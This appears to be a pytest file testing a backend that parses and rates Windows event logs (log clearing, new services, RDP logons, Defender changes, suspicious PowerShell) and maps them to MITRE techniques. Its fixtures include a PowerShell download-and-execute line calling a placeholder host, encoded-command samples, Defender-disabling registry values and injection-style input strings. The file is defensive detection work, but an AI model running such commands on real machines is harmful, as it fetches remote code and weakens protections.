import sys
from pathlib import Path
from typing import Any, Dict

from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.main import app  # noqa: E402
from backend.modules import event_logs  # noqa: E402
from backend.schemas import EventLogResponse  # noqa: E402

client = TestClient(app)


def test_collect_event_logs_clamps_hours_and_parses_all_categories(monkeypatch):
    captured_hours = []

    def fake_fetch(hours: int) -> Dict[str, Any]:
        captured_hours.append(hours)
        return {
            "system": [
                {
                    "timestamp": "2026-11-24 10:00:00",
                    "event_id": 104,
                    "username": "AdminUser",
                    "domain": "WORKSTATION",
                    "channel": "System",
                    "message": "The System log file was cleared.",
                },
                {
                    "timestamp": "2026-11-24 10:05:00",
                    "event_id": 7045,
                    "service_name": "EvilUpdater",
                    "image_path": r"C:\Users\Alice\AppData\Local\Temp\evil.exe",
                    "start_type": "auto start",
                    "account_name": "LocalSystem",
                    "message": "",
                },
            ],
            "security": [
                {
                    "timestamp": "2026-11-24 10:10:00",
                    "event_id": 1102,
                    "username": "Intruder",
                    "domain": "WORKSTATION",
                    "message": "The audit log was cleared.",
                },
                {
                    "timestamp": "2026-11-24 10:02:00",
                    "event_id": 4625,
                    "username": "Administrator",
                    "domain": "WORKSTATION",
                    "status": "0xc000006d",
                    "sub_status": "0xc000006a",
                    "logon_type": "3",
                    "source_ip": "198.51.100.22",
                    "message": "",
                },
                # Type 3 remote network logon -> included as Session / Logon (access_mode='remote')
                {
                    "timestamp": "2026-11-24 10:03:00",
                    "event_id": 4624,
                    "logon_type": "3",
                    "username": "SvcAccount",
                    "domain": "WORKSTATION",
                    "source_ip": "10.0.0.5",
                },
                # Type 10 private IP -> Info
                {
                    "timestamp": "2026-11-24 10:04:00",
                    "event_id": 4624,
                    "logon_type": "10",
                    "username": "Alice",
                    "domain": "WORKSTATION",
                    "source_ip": "192.168.1.50",
                },
                # Type 10 external IP -> High
                {
                    "timestamp": "2026-11-24 10:08:00",
                    "event_id": 4624,
                    "logon_type": "10",
                    "username": "AdminBackdoor",
                    "domain": "WORKSTATION",
                    "source_ip": "45.33.32.156",
                },
            ],
            "security_restricted": False,
            "powershell": [
                # Benign -> excluded
                {
                    "timestamp": "2026-11-24 10:01:00",
                    "event_id": 4104,
                    "script_block": "Write-Host 'Routine health check'",
                    "path": "",
                },
                # Suspicious + >300 chars -> included & truncated
                {
                    "timestamp": "2026-11-24 10:09:00",
                    "event_id": 4104,
                    "script_block": "powershell -ExecutionPolicy Bypass -enc " + ("A" * 400),
                    "path": r"C:\Users\Alice\Temp\run.ps1",
                    "user_sid": "S-1-5-21-1001",
                },
            ],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    res = event_logs.collect_event_logs(hours=500)
    assert captured_hours == [168]
    assert res.hours_scanned == 168
    assert res.security_log_restricted is False
    assert res.log_cleared_count == 2
    assert res.new_service_count == 1
    assert res.failed_logon_count == 1
    assert res.rdp_logon_count == 2
    assert res.suspicious_ps_count == 1
    assert res.total_events == 8
    assert res.critical_count == 2
    assert res.high_count == 3  # 7045 + external RDP 4624 + suspicious PS 4104

    # Verify descending timestamp sort
    timestamps = [e.timestamp for e in res.events]
    assert timestamps == sorted(timestamps, reverse=True)
    assert res.events[0].event_id == 1102
    assert res.events[0].severity == "Critical"

    # Verify PowerShell truncation to <= 300 chars
    ps_entry = next(e for e in res.events if e.event_id == 4104)
    assert ps_entry.category == "Suspicious PowerShell"
    assert len(ps_entry.details) <= 300
    assert ps_entry.details.endswith("...")

    # Verify RDP severities (external High vs private Info) and Type 3 remote classification
    rdp_entries = [e for e in res.events if e.event_id == 4624 and e.category == "RDP Logon"]
    assert len(rdp_entries) == 2
    ext_rdp = next(e for e in rdp_entries if e.source_ip == "45.33.32.156")
    priv_rdp = next(e for e in rdp_entries if e.source_ip == "192.168.1.50")
    assert ext_rdp.severity == "High"
    assert priv_rdp.severity == "Info"
    type3_entry = next(e for e in res.events if e.event_id == 4624 and e.logon_type == "3")
    assert type3_entry.access_mode == "remote"
    assert type3_entry.source_ip == "10.0.0.5"

    # Clamp lower bound
    res_low = event_logs.collect_event_logs(hours=0)
    assert res_low.hours_scanned == 1


def test_failed_logons_capped_at_50_with_accurate_count_and_total_capped_at_150(monkeypatch):
    def fake_fetch(hours: int) -> Dict[str, Any]:
        failed = [
            {
                "timestamp": f"2026-11-24 08:{i // 60:02d}:{i % 60:02d}",
                "event_id": 4625,
                "username": f"user{i}",
                "domain": "HOST",
                "status": "0xc000006d",
                "sub_status": "0xc000006a",
                "logon_type": "3",
                "source_ip": "198.51.100.10",
            }
            for i in range(65)
        ]
        services = [
            {
                "timestamp": f"2026-11-24 09:{i // 60:02d}:{i % 60:02d}",
                "event_id": 7045,
                "service_name": f"Svc{i}",
                "image_path": rf"C:\Temp\svc{i}.exe",
            }
            for i in range(120)
        ]
        return {
            "system": services,
            "security": failed,
            "security_restricted": False,
            "powershell": [],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    res = event_logs.collect_event_logs(hours=24)
    assert res.failed_logon_count == 65
    assert res.new_service_count == 120
    # 50 capped failed logons + 120 services = 170 -> capped at 150 total returned
    assert res.total_events == 150
    assert len(res.events) == 150
    failed_in_returned = [e for e in res.events if e.event_id == 4625]
    assert len(failed_in_returned) <= 50


def test_security_log_restricted_continues_gracefully(monkeypatch):
    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [
                {
                    "timestamp": "2026-11-24 11:00:00",
                    "event_id": 7045,
                    "service_name": "TestSvc",
                    "image_path": r"C:\ProgramData\test.exe",
                }
            ],
            "security": [],
            "security_restricted": True,
            "powershell": [
                {
                    "timestamp": "2026-11-24 11:05:00",
                    "event_id": 4104,
                    "script_block": "IEX (New-Object Net.WebClient).DownloadString('http://evil.local/a.ps1')",
                }
            ],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    res = client.get("/api/v1/event-logs?hours=24")
    assert res.status_code == 200
    parsed = EventLogResponse.model_validate(res.json())
    assert parsed.hours_scanned == 24
    assert parsed.security_log_restricted is True
    assert parsed.new_service_count == 1
    assert parsed.suspicious_ps_count == 1
    assert parsed.total_events == 2


def test_event_logs_populate_mitre_techniques(monkeypatch):
    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [
                {"timestamp": "2026-11-25 10:00:00", "event_id": 104, "username": "Admin", "channel": "System"},
                {"timestamp": "2026-11-25 10:01:00", "event_id": 7045, "service_name": "EvilSvc", "image_path": r"C:\Temp\a.exe"},
            ],
            "security": [
                {"timestamp": "2026-11-25 10:02:00", "event_id": 1102, "username": "Admin"},
                {"timestamp": "2026-11-25 10:03:00", "event_id": 4625, "username": "Admin", "source_ip": "198.51.100.1"},
                {"timestamp": "2026-11-25 10:04:00", "event_id": 4624, "logon_type": "10", "username": "Admin", "source_ip": "45.33.32.156"},
            ],
            "security_restricted": False,
            "powershell": [
                {"timestamp": "2026-11-25 10:05:00", "event_id": 4104, "script_block": "powershell -enc SQBFAFgA"},
            ],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    res = event_logs.collect_event_logs(hours=24)
    by_id = {e.event_id: e.mitre_techniques for e in res.events}
    assert by_id[104] == ["T1070.001"]
    assert by_id[1102] == ["T1070.001"]
    assert by_id[7045] == ["T1543.003"]
    assert by_id[4625] == ["T1110"]
    assert by_id[4624] == ["T1021.001"]
    assert by_id[4104] == ["T1059.001"]


def _parse_sse_events(raw_text: str):
    import json

    events = []
    for block in raw_text.strip().split("\n\n"):
        ev_name = None
        data_lines = []
        for line in block.splitlines():
            if line.startswith("event:"):
                ev_name = line[6:].strip()
            elif line.startswith("data:"):
                data_lines.append(line[5:].strip())
        if ev_name and data_lines:
            events.append((ev_name, json.loads("\n".join(data_lines))))
    return events


def test_event_logs_stream_emits_progress_and_complete(monkeypatch):
    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [
                {"timestamp": "2026-11-25 10:01:00", "event_id": 7045, "service_name": "TestSvc", "image_path": r"C:\Temp\a.exe"},
            ],
            "security": [
                {"timestamp": "2026-11-25 10:02:00", "event_id": 1102, "username": "Admin"},
            ],
            "security_restricted": False,
            "powershell": [
                {"timestamp": "2026-11-25 10:05:00", "event_id": 4104, "script_block": "powershell -enc SQBFAFgA"},
            ],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    res = client.get("/api/v1/event-logs/stream?hours=24")
    assert res.status_code == 200
    assert "text/event-stream" in res.headers.get("content-type", "")
    events = _parse_sse_events(res.text)
    progress_events = [payload for name, payload in events if name == "progress"]
    complete_events = [payload for name, payload in events if name == "complete"]

    assert len(complete_events) == 1
    parsed = EventLogResponse.model_validate(complete_events[0])
    assert parsed.hours_scanned == 24
    assert parsed.total_events == 3

    assert [p["stage_key"] for p in progress_events] == [
        "ev_security",
        "ev_system",
        "ev_rdp_winrm",
        "ev_defender_tasks",
        "ev_powershell",
        "ev_correlate",
        "complete",
    ]
    assert [p["percent"] for p in progress_events] == [15, 35, 50, 68, 82, 92, 100]


def test_xml_parsing_rdp_account_task_winrm_defender_locale_independent(monkeypatch):
    rdp_1149_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>1149</EventID><TimeCreated SystemTime='2026-11-25T10:15:00.000Z'/></System>"
        "<UserData><EventXML><Param1>AdminBackdoor</Param1><Param2>CORP</Param2><Param3>45.33.32.156</Param3></EventXML></UserData>"
        "</Event>"
    )
    rdp_21_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>21</EventID><TimeCreated SystemTime='2026-11-25T10:16:00.000Z'/></System>"
        "<UserData><EventXML><User>CORP\\Alice</User><SessionID>2</SessionID><Address>8.8.4.4</Address></EventXML></UserData>"
        "</Event>"
    )
    rdp_25_local_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>25</EventID><TimeCreated SystemTime='2026-11-25T10:16:30.000Z'/></System>"
        "<UserData><EventXML><User>CORP\\Bob</User><SessionID>3</SessionID><Address>LOCAL</Address></EventXML></UserData>"
        "</Event>"
    )
    sec_4720_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>4720</EventID><TimeCreated SystemTime='2026-11-25T10:17:00.000Z'/></System>"
        "<EventData>"
        "<Data Name='TargetUserName'>hidden$</Data>"
        "<Data Name='TargetDomainName'>WORKSTATION</Data>"
        "<Data Name='SubjectUserName'>Administrator</Data>"
        "<Data Name='SubjectDomainName'>WORKSTATION</Data>"
        "</EventData></Event>"
    )
    sec_4722_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>4722</EventID><TimeCreated SystemTime='2026-11-25T10:17:10.000Z'/></System>"
        "<EventData>"
        "<Data Name='TargetUserName'>Guest</Data>"
        "<Data Name='TargetDomainName'>WORKSTATION</Data>"
        "<Data Name='SubjectUserName'>Administrator</Data>"
        "</EventData></Event>"
    )
    sec_4732_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>4732</EventID><TimeCreated SystemTime='2026-11-25T10:17:20.000Z'/></System>"
        "<EventData>"
        "<Data Name='TargetUserName'>Administrators</Data>"
        "<Data Name='MemberName'>CN=hidden$,CN=Users</Data>"
        "<Data Name='SubjectUserName'>Administrator</Data>"
        "</EventData></Event>"
    )
    sec_4698_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>4698</EventID><TimeCreated SystemTime='2026-11-25T10:17:30.000Z'/></System>"
        "<EventData>"
        "<Data Name='TaskName'>\\Updater\\EvilSync</Data>"
        "<Data Name='TaskContent'>&lt;Command&gt;powershell.exe -enc AAAA&lt;/Command&gt;</Data>"
        "<Data Name='SubjectUserName'>Administrator</Data>"
        "</EventData></Event>"
    )
    ts_106_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>106</EventID><TimeCreated SystemTime='2026-11-25T10:18:00.000Z'/></System>"
        "<EventData>"
        "<Data Name='TaskName'>\\CustomTasks\\BeaconPersistence</Data>"
        "<Data Name='UserContext'>NT AUTHORITY\\SYSTEM</Data>"
        "</EventData></Event>"
    )
    winrm_91_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>91</EventID><TimeCreated SystemTime='2026-11-25T10:18:30.000Z'/></System>"
        "<EventData>"
        "<Data Name='resourceUri'>http://schemas.microsoft.com/powershell/Microsoft.PowerShell</Data>"
        "<Data Name='shellId'>1234-ABCD</Data>"
        "</EventData></Event>"
    )
    def_1116_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>1116</EventID><TimeCreated SystemTime='2026-11-25T10:19:00.000Z'/></System>"
        "<EventData>"
        "<Data Name='Threat Name'>HackTool:Win64/Mimikatz</Data>"
        "<Data Name='Path'>file:_C:\\Users\\Public\\mimi.exe</Data>"
        "<Data Name='Process Name'>cmd.exe</Data>"
        "<Data Name='Detection User'>WORKSTATION\\Alice</Data>"
        "</EventData></Event>"
    )
    def_5001_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>5001</EventID><TimeCreated SystemTime='2026-11-25T10:19:30.000Z'/></System>"
        "<EventData><Data Name='Product Name'>Microsoft Defender Antivirus</Data></EventData></Event>"
    )
    def_5007_xml = (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System><EventID>5007</EventID><TimeCreated SystemTime='2026-11-25T10:20:00.000Z'/></System>"
        "<EventData>"
        "<Data Name='Old Value'></Data>"
        "<Data Name='New Value'>HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Temp = 0x0</Data>"
        "</EventData></Event>"
    )

    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [],
            "security": [
                {"xml": sec_4720_xml},
                {"xml": sec_4722_xml},
                {"xml": sec_4732_xml},
                {"xml": sec_4698_xml},
            ],
            "security_restricted": False,
            "rdp": [
                {"xml": rdp_1149_xml},
                {"xml": rdp_21_xml},
                {"xml": rdp_25_local_xml},
            ],
            "defender": [
                {"xml": def_1116_xml},
                {"xml": def_5001_xml},
                {"xml": def_5007_xml},
            ],
            "taskscheduler": [{"xml": ts_106_xml}],
            "winrm": [{"xml": winrm_91_xml}],
            "powershell": [],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)

    res = event_logs.collect_event_logs(hours=24)
    by_id = {e.event_id: e for e in res.events}

    # RDP 1149 & 21/25
    assert by_id[1149].log_name == "RDP"
    assert by_id[1149].username == "CORP\\AdminBackdoor"
    assert by_id[1149].source_ip == "45.33.32.156"
    assert by_id[1149].severity == "High"
    assert by_id[1149].mitre_techniques == ["T1021.001"]

    assert by_id[21].username == "CORP\\Alice"
    assert by_id[21].source_ip == "8.8.4.4"
    assert by_id[21].severity == "High"

    assert by_id[25].username == "CORP\\Bob"
    assert by_id[25].source_ip == ""  # LOCAL ignored
    assert by_id[25].severity == "Info"

    # Security Account/Group/Task
    assert by_id[4720].severity == "High"
    assert by_id[4720].mitre_techniques == ["T1136.001"]
    assert "hidden$" in by_id[4720].summary

    assert by_id[4722].severity == "High"  # Guest enabled
    assert by_id[4722].mitre_techniques == ["T1098"]

    assert by_id[4732].severity == "High"
    assert by_id[4732].mitre_techniques == ["T1098"]
    assert "Administrators" in by_id[4732].summary

    assert by_id[4698].severity == "High"
    assert by_id[4698].mitre_techniques == ["T1053.005"]

    # TaskScheduler 106 & WinRM 91
    assert by_id[106].log_name == "TaskScheduler"
    assert by_id[106].severity in ("Medium", "High")
    assert by_id[106].mitre_techniques == ["T1053.005"]

    assert by_id[91].log_name == "WinRM"
    assert by_id[91].severity == "High"
    assert by_id[91].mitre_techniques == ["T1021.006"]

    # Defender 1116, 5001, 5007
    assert by_id[1116].log_name == "Defender"
    assert by_id[1116].severity == "High"
    assert by_id[1116].mitre_techniques == ["T1204"]
    assert "Mimikatz" in by_id[1116].summary

    assert by_id[5001].severity == "High"
    assert by_id[5001].mitre_techniques == ["T1562.001"]

    assert by_id[5007].severity == "High"
    assert by_id[5007].mitre_techniques == ["T1562.001"]
    assert "Exclusions" in by_id[5007].details


def test_boot_shutdown_and_power_loss_events_12_13_6005_6006_6008_41(monkeypatch):
    def _sys_xml(ev_id: int, provider: str, ts: str, extra_data: str = "") -> str:
        return (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            f"<System><Provider Name='{provider}'/><EventID>{ev_id}</EventID>"
            f"<TimeCreated SystemTime='{ts}'/></System>"
            f"<EventData>{extra_data}</EventData></Event>"
        )

    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [
                {"xml": _sys_xml(12, "Microsoft-Windows-Kernel-General", "2026-11-25T08:00:00.000Z", "<Data Name='StartTime'>2026-11-25T08:00:00Z</Data>")},
                {"xml": _sys_xml(6005, "EventLog", "2026-11-25T08:00:05.000Z")},
                {"xml": _sys_xml(6006, "EventLog", "2026-11-25T09:00:00.000Z")},
                {"xml": _sys_xml(13, "Microsoft-Windows-Kernel-General", "2026-11-25T09:00:02.000Z", "<Data Name='StopTime'>2026-11-25T09:00:02Z</Data>")},
                {"xml": _sys_xml(6008, "EventLog", "2026-11-25T10:00:00.000Z", "<Data>09:55:00</Data><Data>2026-11-25</Data>")},
                {"xml": _sys_xml(41, "Microsoft-Windows-Kernel-Power", "2026-11-25T10:00:03.000Z", "<Data Name='BugcheckCode'>0</Data><Data Name='PowerButtonTimestamp'>0</Data>")},
            ],
            "security": [],
            "security_restricted": False,
            "rdp": [],
            "defender": [],
            "taskscheduler": [],
            "winrm": [],
            "powershell": [],
            "pnp": [],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)
    res = event_logs.collect_event_logs(hours=24)

    by_id = {e.event_id: e for e in res.events}
    assert set(by_id.keys()) == {12, 13, 6005, 6006, 6008, 41}
    assert by_id[12].category == "System Boot / Shutdown"
    assert by_id[12].severity == "Info"
    assert by_id[13].severity == "Info"
    assert by_id[6005].severity == "Info"
    assert by_id[6006].severity == "Info"
    assert by_id[6008].severity == "Medium"
    assert by_id[41].severity == "Medium"

    summary = res.session_and_boot_summary
    assert summary["boot_shutdown_count"] == 6
    assert summary["unexpected_shutdown_count"] == 2
    assert len(summary["boot_shutdown_events"]) == 6
    assert {b["event_id"] for b in summary["boot_shutdown_events"]} == {12, 13, 6005, 6006, 6008, 41}


def test_logon_logoff_lock_unlock_and_physical_vs_remote_classification(monkeypatch):
    def _sec_xml(ev_id: int, ts: str, fields: Dict[str, str]) -> str:
        data_xml = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in fields.items())
        return (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            f"<System><EventID>{ev_id}</EventID><TimeCreated SystemTime='{ts}'/></System>"
            f"<EventData>{data_xml}</EventData></Event>"
        )

    def fake_fetch(hours: int) -> Dict[str, Any]:
        return {
            "system": [],
            "security": [
                # Physical / Local: LogonType 2, 7, 11
                {"xml": _sec_xml(4624, "2026-11-25T09:00:00.000Z", {"TargetUserName": "Alice", "TargetDomainName": "WORKSTATION", "LogonType": "2", "TargetLogonId": "0x1111", "WorkstationName": "WORKSTATION", "IpAddress": "-"})},
                {"xml": _sec_xml(4624, "2026-11-25T09:30:00.000Z", {"TargetUserName": "Alice", "TargetDomainName": "WORKSTATION", "LogonType": "7", "TargetLogonId": "0x1112", "WorkstationName": "WORKSTATION", "IpAddress": "127.0.0.1"})},
                {"xml": _sec_xml(4624, "2026-11-25T09:35:00.000Z", {"TargetUserName": "Alice", "TargetDomainName": "CORP", "LogonType": "11", "TargetLogonId": "0x1113", "WorkstationName": "LAPTOP01", "IpAddress": "-"})},
                # Lock (4800) & Unlock (4801)
                {"xml": _sec_xml(4800, "2026-11-25T09:20:00.000Z", {"TargetUserName": "Alice", "TargetDomainName": "WORKSTATION", "TargetLogonId": "0x1111"})},
                {"xml": _sec_xml(4801, "2026-11-25T09:29:59.000Z", {"TargetUserName": "Alice", "TargetDomainName": "WORKSTATION", "TargetLogonId": "0x1111"})},
                # Remote: LogonType 10 & LogonType 3
                {"xml": _sec_xml(4624, "2026-11-25T10:00:00.000Z", {"TargetUserName": "AdminOps", "TargetDomainName": "CORP", "LogonType": "10", "TargetLogonId": "0x2222", "WorkstationName": "JUMPBOX01", "IpAddress": "198.51.100.44"})},
                {"xml": _sec_xml(4624, "2026-11-25T10:05:00.000Z", {"TargetUserName": "Bob", "TargetDomainName": "CORP", "LogonType": "3", "TargetLogonId": "0x2223", "WorkstationName": "FILESRV01", "IpAddress": "10.10.20.30"})},
                # Automated / Background: LogonType 5 (noisy service -> filtered), LogonType 4 (batch)
                {"xml": _sec_xml(4624, "2026-11-25T10:06:00.000Z", {"TargetUserName": "SYSTEM", "TargetDomainName": "NT AUTHORITY", "LogonType": "5", "TargetLogonId": "0x3333"})},
                {"xml": _sec_xml(4624, "2026-11-25T10:07:00.000Z", {"TargetUserName": "BackupTaskUser", "TargetDomainName": "CORP", "LogonType": "4", "TargetLogonId": "0x3334"})},
                # Logoffs: 4634 & 4647 preserving TargetLogonId
                {"xml": _sec_xml(4634, "2026-11-25T10:15:00.000Z", {"TargetUserName": "Bob", "TargetDomainName": "CORP", "LogonType": "3", "TargetLogonId": "0x2223"})},
                {"xml": _sec_xml(4647, "2026-11-25T10:20:00.000Z", {"TargetUserName": "Alice", "TargetDomainName": "WORKSTATION", "TargetLogonId": "0x1111"})},
            ],
            "security_restricted": False,
            "rdp": [
                {
                    "xml": (
                        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                        "<System><EventID>1149</EventID><TimeCreated SystemTime='2026-11-25T09:59:55.000Z'/></System>"
                        "<UserData><EventXML><Param1>AdminOps</Param1><Param2>CORP</Param2><Param3>198.51.100.44</Param3></EventXML></UserData>"
                        "</Event>"
                    )
                }
            ],
            "winrm": [
                {
                    "xml": (
                        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                        "<System><EventID>91</EventID><TimeCreated SystemTime='2026-11-25T10:10:00.000Z'/></System>"
                        "<EventData><Data Name='resourceUri'>http://schemas.microsoft.com/powershell/Microsoft.PowerShell</Data><Data Name='shellId'>ABCD-99</Data></EventData>"
                        "</Event>"
                    )
                }
            ],
            "defender": [],
            "taskscheduler": [],
            "powershell": [],
            "pnp": [],
        }

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fake_fetch)
    res = event_logs.collect_event_logs(hours=24)

    # LogonType 5 SYSTEM noise is filtered out, while classifier itself classifies Type 5 as automated_background
    assert event_logs.classify_access_mode(4624, "5") == "automated_background"
    assert not any(e.event_id == 4624 and e.logon_type == "5" for e in res.events)

    # Verify physical_local events (4624 Types 2/7/11, 4800, 4801, 4647)
    phys_events = [e for e in res.events if e.access_mode == "physical_local"]
    assert {e.event_id for e in phys_events} == {4624, 4800, 4801, 4647}
    assert {e.logon_type for e in phys_events if e.event_id == 4624} == {"2", "7", "11"}

    # Verify remote events (4624 Types 10/3, 4634 Type 3, RDP 1149, WinRM 91)
    rem_events = [e for e in res.events if e.access_mode == "remote"]
    assert {e.event_id for e in rem_events} == {4624, 4634, 1149, 91}
    rdp_4624 = next(e for e in rem_events if e.event_id == 4624 and e.logon_type == "10")
    assert rdp_4624.workstation_name == "JUMPBOX01"
    assert rdp_4624.target_logon_id == "0x2222"
    assert rdp_4624.source_ip == "198.51.100.44"

    # Verify 4634 & 4647 preserve TargetLogonId
    ev_4634 = next(e for e in res.events if e.event_id == 4634)
    ev_4647 = next(e for e in res.events if e.event_id == 4647)
    assert ev_4634.target_logon_id == "0x2223"
    assert ev_4647.target_logon_id == "0x1111"

    # Verify automated_background for LogonType 4
    bg_events = [e for e in res.events if e.access_mode == "automated_background"]
    assert len(bg_events) == 1
    assert bg_events[0].logon_type == "4"

    # Verify session_and_boot_summary counts & distinct_remote_ips
    summary = res.session_and_boot_summary
    assert summary["physical_local_count"] == 6  # 4624(2,7,11) + 4800 + 4801 + 4647
    assert summary["remote_count"] == 5  # 4624(10,3) + 4634(3) + 1149 + 91
    assert summary["automated_background_count"] == 1
    assert summary["distinct_remote_ips"] == ["10.10.20.30", "198.51.100.44"]
    assert summary["logoff_count"] == 2
    assert summary["lock_unlock_count"] == 2


def test_defender_5007_severity_calibration():
    raw_records = [
        {
            "timestamp": "2026-11-26 10:00:00",
            "event_id": 5007,
            "new_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\UX Configuration\ToastOrSsoTrigger = 0x1",
            "old_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\UX Configuration\ToastOrSsoTrigger = 0x0",
        },
        {
            "timestamp": "2026-11-26 10:01:00",
            "event_id": 5007,
            "new_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\CoreService\WdConfigHash = ABC123",
            "old_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\CoreService\WdConfigHash = OLD123",
        },
        {
            "timestamp": "2026-11-26 10:02:00",
            "event_id": 5007,
            "new_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\AVSignatureVersion = 1.421.0.0",
            "old_value": "",
        },
        {
            "timestamp": "2026-11-26 10:03:00",
            "event_id": 5007,
            "new_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Scan\LastQuickScanTime = 1337000",
            "old_value": "",
        },
        {
            "timestamp": "2026-11-26 10:04:00",
            "event_id": 5007,
            "new_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp = 0x0",
            "old_value": "",
        },
        {
            "timestamp": "2026-11-26 10:05:00",
            "event_id": 5007,
            "new_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1",
            "old_value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x0",
        },
    ]

    entries = event_logs._parse_defender_events(raw_records)
    assert len(entries) == 6  # All 5007 events kept in timeline (no blind spots)

    by_ts = {e.timestamp: e for e in entries}
    for routine_ts in (
        "2026-11-26 10:00:00",
        "2026-11-26 10:01:00",
        "2026-11-26 10:02:00",
        "2026-11-26 10:03:00",
    ):
        assert by_ts[routine_ts].severity == "Info"
        assert by_ts[routine_ts].mitre_techniques == []

    for critical_ts in ("2026-11-26 10:04:00", "2026-11-26 10:05:00"):
        assert by_ts[critical_ts].severity == "High"
        assert by_ts[critical_ts].mitre_techniques == ["T1562.001"]


# =============================================================================
# v2.7.1 — Selective Custom Event ID & Channel Scan Tests
# =============================================================================


def test_parse_custom_event_ids_validation_and_dedup():
    import pytest

    assert event_logs.parse_custom_event_ids(None) == []
    assert event_logs.parse_custom_event_ids("") == []
    assert event_logs.parse_custom_event_ids("   \t  ") == []

    assert event_logs.parse_custom_event_ids("4720") == [4720]
    assert event_logs.parse_custom_event_ids(" 4720 , 4732 , 4720 ") == [4720, 4732]
    assert event_logs.parse_custom_event_ids("1, 65535") == [1, 65535]

    for bad in (
        ", , ",
        "4720 or 1=1",
        "0",
        "70000",
        "-4720",
        "abc",
        "1,2,3,4,5,6,7,8,9,10,11",
    ):
        with pytest.raises(ValueError):
            event_logs.parse_custom_event_ids(bad)


def test_api_rejects_invalid_channel_and_event_ids_with_400():
    res_chan = client.get("/api/v1/event-logs?hours=24&event_ids=4720&channel=InvalidChannel")
    assert res_chan.status_code == 400

    res_ids = client.get("/api/v1/event-logs?hours=24&event_ids=4720%20or%201=1&channel=Security")
    assert res_ids.status_code == 400

    res_empty_commas = client.get("/api/v1/event-logs?hours=24&event_ids=,%20,&channel=all")
    assert res_empty_commas.status_code == 400


def test_custom_scan_uses_bounded_wevtutil_xpath_and_skips_default_scan(monkeypatch):
    import subprocess as _sp

    default_called = []

    def fail_if_default_called(hours: int):
        default_called.append(hours)
        raise AssertionError("Default scan must NOT run during selective custom scan")

    monkeypatch.setattr(event_logs, "_fetch_raw_event_logs", fail_if_default_called)

    captured_cmds = []

    def fake_subprocess_run(cmd, **kwargs):
        captured_cmds.append(cmd)
        chan = cmd[2]
        if chan == "Security":
            xml_out = (
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                "<System><Provider Name='Microsoft-Windows-Security-Auditing'/>"
                "<EventID>4720</EventID><Level>0</Level>"
                "<TimeCreated SystemTime='2026-11-26T10:15:00.000Z'/>"
                "<Channel>Security</Channel></System>"
                "<EventData>"
                "<Data Name='TargetUserName'>BackdoorAdmin</Data>"
                "<Data Name='TargetDomainName'>CORP</Data>"
                "<Data Name='SubjectUserName'>Administrator</Data>"
                "</EventData></Event>"
            )
            return _sp.CompletedProcess(cmd, 0, stdout=xml_out, stderr="")
        return _sp.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(event_logs.subprocess, "run", fake_subprocess_run)

    res = client.get("/api/v1/event-logs?hours=24&event_ids=4720,4732&channel=Security")
    assert res.status_code == 200
    assert default_called == []
    assert len(captured_cmds) == 1

    cmd = captured_cmds[0]
    assert cmd[0] == "wevtutil"
    assert cmd[1] == "qe"
    assert cmd[2] == "Security"
    assert "/rd:true" in cmd
    assert "/c:200" in cmd
    q_arg = next(a for a in cmd if a.startswith("/q:"))
    assert "(EventID=4720 or EventID=4732)" in q_arg
